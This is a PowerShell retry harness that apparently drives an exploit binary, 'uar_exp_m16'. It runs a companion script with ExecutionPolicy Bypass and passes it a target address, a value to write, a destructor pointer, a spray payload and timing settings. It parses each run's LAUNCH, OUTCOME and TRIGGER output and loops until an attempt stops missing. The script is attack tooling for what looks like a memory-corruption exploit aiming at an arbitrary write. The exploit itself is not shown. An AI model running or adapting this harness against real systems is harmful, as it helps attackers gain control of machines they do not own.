param(
  [int]$Count = 20,
  [int]$Base = 380000,
  [string]$TagPrefix = 'runL',
  [string]$Target = '0x0',
  [string]$Value = '1',
  [string]$Destructor = '0x0',
  [int]$Users = 1,
  [string]$Bin = 'uar_exp_m16',
  [int]$Delay = 80
)
$ErrorActionPreference = 'Continue'
$invoke = Join-Path $PSScriptRoot 'invoke_full.ps1'
for ($i = 1; $i -le $Count; $i++) {
  $tag = "$TagPrefix$i"
  $params = @(
    '-Attempts','1','-Base',"$Base",'-Delay',"$Delay",'-Hot','620','-Mode','0',
    '-Payload','4096','-Diag','0','-SleepUs','1000000',
    '-Target',$Target,'-Value',$Value,'-Users',"$Users",
    '-Destructor',$Destructor,'-Sf','0','-SpyV','0','-SpyCpu','1',
    '-SpyOoo','0','-ExtraV','0','-SpinHold','0','-Hop','0','-RpHot','0',
    '-Bin',$Bin,'-TimeoutSec','60','-Tag',$tag
  )
  $out = & powershell -NoProfile -ExecutionPolicy Bypass -File $invoke @params 2>&1 | Out-String
  $lines = $out -split "`r?`n"
  $launch  = ($lines | Where-Object { $_ -match '^LAUNCH' } | Select-Object -First 1)
  $outcome = ($lines | Where-Object { $_ -match '^OUTCOME' } | Select-Object -First 1)
  $gate    = ($lines | Where-Object { $_ -match 'GATE (ok|none)' } | Select-Object -Last 1)
  $trig    = ($lines | Where-Object { $_ -match '^TRIGGER returned|SURVIVED|TRIGGER victim' } | Select-Object -First 3) -join ' | '
  Write-Host ("[{0}] {1}" -f $i, ($launch -replace '^LAUNCH ','' ))
  Write-Host ("    {0} | {1} | {2}" -f $outcome, $gate, $trig)
  if ($outcome -notmatch 'OUTCOME MISS') {
    Write-Host 'STOP: non-MISS outcome'
    break
  }
  Start-Sleep -Milliseconds 300
}
